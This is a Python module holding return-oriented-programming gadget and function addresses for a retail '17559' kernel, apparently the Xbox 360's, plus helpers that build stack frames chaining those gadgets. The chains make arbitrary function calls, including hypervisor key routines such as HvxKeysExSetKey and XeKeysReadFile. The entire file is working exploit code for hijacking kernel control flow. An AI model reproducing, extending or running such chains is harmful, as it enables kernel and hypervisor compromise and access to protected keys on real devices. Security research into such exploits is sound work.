"""Retail 17559 kernel ROP gadgets and functions."""

LWZ_DISP = 0x30  # lwz_r3_off_r3_disp

GADGETS = {
    # addi      r1, r1, 0x60
    # lwz       r12, var_8(r1)
    # mtlr      r12
    # ld        r31, var_10(r1)
    # blr
    "rest31": 0x800664B0,
    # addi      r1, r1, 0x90
    # b         __restgprlr_25
    "rest25": 0x80061B70,
    # addi      r1, r1, 0x70
    # b         __restgprlr_29
    "rest29": 0x800619B4,
    # mr        r11, r31
    # mr        r3, r11
    # addi      r1, r1, 0x70
    # lwz       r12, var_8(r1)
    # mtlr      r12
    # ld        r30, var_18(r1)
    # ld        r31, var_10(r1)
    # blr
    "mr_r11_r31": 0x800C8748,
    # mr        r3, r31
    # addi      r1, r1, 0x70
    # lwz       r12, var_8(r1)
    # mtlr      r12
    # ld        r31, var_10(r1)
    # blr
    "mr_r3_r31": 0x800661E4,
    # mtctr     r31
    # bctrl
    # addi      r1, r1, 0x60
    # lwz       r12, var_8(r1)
    # mtlr      r12
    # ld        r31, var_10(r1)
    # blr
    "cf_dispatch": 0x8007B0AC,
    # mr        r8, r25
    # mr        r7, r26
    # mr        r6, r27
    # mr        r5, r28
    # mr        r4, r29
    # mr        r3, r31
    # mtctr     r11
    # bctrl
    # ... exit via r11
    "cf_preload_exit_r11": 0x800F68CC,
    # mr        r5, r30
    # mr        r4, r29
    # mr        r3, r31
    # mtctr     r11
    # bctrl
    # ... exit via r11
    "cf_preload_r5_r4_r3_exit_r11": 0x8009DE0C,
    # lwz       r3, 0x30(r3)
    # blr
    "lwz_r3": 0x80130F60,
    # lwz       r1, 0(r1)
    # mtmsr     r8
    # lwz       r12, -8(r1)
    # mtlr      r12
    # blr
    "pivot": 0x80078D90,
    # addi      r1, r31, 0x70
    # lwz       r12, var_8(r1)
    # mtlr      r12
    # ld        r30, var_18(r1)
    # ld        r31, var_10(r1)
    # blr
    "pivot_r31": 0x80071658,
    # lwz       r11, 0x50(r1)
    # rlwinm    r3, r11, 0xe, 0x1f, 0x1f
    # addi      r1, r1, 0x60
    # lwz       r12, var_8(r1)
    # mtlr      r12
    # blr
    "load_r11": 0x80069788,
    # lwz       r11, 0x58(r1)
    # lwz       r3, 0x50(r1)
    # mtctr     r11
    # bctrl
    # mr        r3, r31
    # addi      r1, r1, 0x90
    # b         __restgprlr_28
    "call_stack_rest28": 0x8007C238,
    # lwz       r11, 0x100(r13)
    # lbz       r3, 0x73(r11)
    # blr
    "GetCurrentThreadR11": 0x80071A74,
    # mr        r3, r11
    # blr
    "MrR3R11": 0x80086258,
}


FUNCS = {
    "memcpy": 0x8010CC40,
    "HvxKeysExSetKey": 0x80108570,
    "HvxCreateImageMapping": 0x800799B0,
    "HvxIptvSetSessionKey": 0x8006FC88,
    "MmAllocatePhysicalMemoryEx": 0x800801D8,
    "DbgBreakPoint": 0x80085EA0,
    "XeKeysReadFile": 0x8010A1B0,
    "XeKeysExCreateKeyVault": 0x8010A598,
    "HvxKeysSetKey": 0x80108480,
    "KeSetAffinityThread": 0x80070378,
    "KeSuspendThread": 0x80070CE0,
    "MmMapPCISpace": 0x8007FFF8,
}


# Gadget activation records
#
# Each `g_<gadget>` writer emits the stack frame consumed by that gadget's tail.
# `saved_lr` names the gadget that consumes the following record.
# rest31 and cf_dispatch share the 0x60 layout.


def g_rest31(b, r31, saved_lr):
    b.fill(0x50)
    b.add(r31 >> 32, r31, saved_lr, 0)


def g_rest29(b, r29, r30, r31, saved_lr):
    b.fill(0x50)
    b.add(
        r29 >> 32,
        r29,
        r30 >> 32,
        r30,
        r31 >> 32,
        r31,
        saved_lr,
        0,
    )


def g_rest25(b, r25, r26, r27, r28, r29, r30, r31, saved_lr):
    b.fill(0x50)
    b.add(
        r25 >> 32,
        r25,
        r26 >> 32,
        r26,
        r27 >> 32,
        r27,
        r28 >> 32,
        r28,
        r29 >> 32,
        r29,
        r30 >> 32,
        r30,
        r31 >> 32,
        r31,
        saved_lr,
        0,
    )


def g_mr_r11_r31(b, r30, r31, saved_lr):
    b.fill(0x58)
    b.add(
        r30 >> 32,
        r30,
        r31 >> 32,
        r31,
        saved_lr,
        0,
    )


def g_mr_r3_r31(b, r31, saved_lr):
    b.fill(0x60)
    b.add(r31 >> 32, r31, saved_lr, 0)


def g_cf_dispatch(b, r31, saved_lr):
    b.fill(0x50)
    b.add(r31 >> 32, r31, saved_lr, 0)


def g_call_stack_rest28(b, r3, func, r29, r30, r31, saved_lr):
    b.fill(0x50)
    b.add(r3, 0, func, 0)
    b.fill(8)
    b.add(
        0,
        0,  # r28
        r29 >> 32,
        r29,
        r30 >> 32,
        r30,
        r31 >> 32,
        r31,
        saved_lr,
        0,
    )


# Macro builders
#
# Each macro starts with a generic g_rest31 record consumed by the preceding
# restore tail.


def m_call_func(
    b,
    func,
    r3=0x3131313131313131,
    r4=0x2929292929292929,
    r5=0x2828282828282828,
    r6=0x2727272727272727,
    r7=0x2626262626262626,
    r8=0x2525252525252525,
):
    # Entry record: restores r31 = &rest31 and LR = &mr_r11_r31.
    g_rest31(b, GADGETS["rest31"], GADGETS["mr_r11_r31"])
    # Move &rest31 into r11 for cf_preload_exit_r11; rest25 preserves r11.
    g_mr_r11_r31(
        b,
        0x3030303030303030,
        0x3131313131313131,
        GADGETS["rest25"],
    )
    # Restore call arguments r3-r8 and LR = &cf_preload_exit_r11.
    g_rest25(
        b,
        r8,
        r7,
        r6,
        r5,
        r4,
        0x3030303030303030,
        r3,
        GADGETS["cf_preload_exit_r11"],
    )
    # cf_preload_exit_r11 bctrl's r11 (&rest31); rest31 consumes this record to load
    # r31 = func and LR = &cf_dispatch, skipping cf_preload_exit_r11's spinlock tail.
    g_rest31(b, func, GADGETS["cf_dispatch"])


def m_dbg_break(b):
    g_rest31(b, FUNCS["DbgBreakPoint"], GADGETS["cf_dispatch"])
    g_cf_dispatch(b, 0x3131313131313131, GADGETS["rest31"])
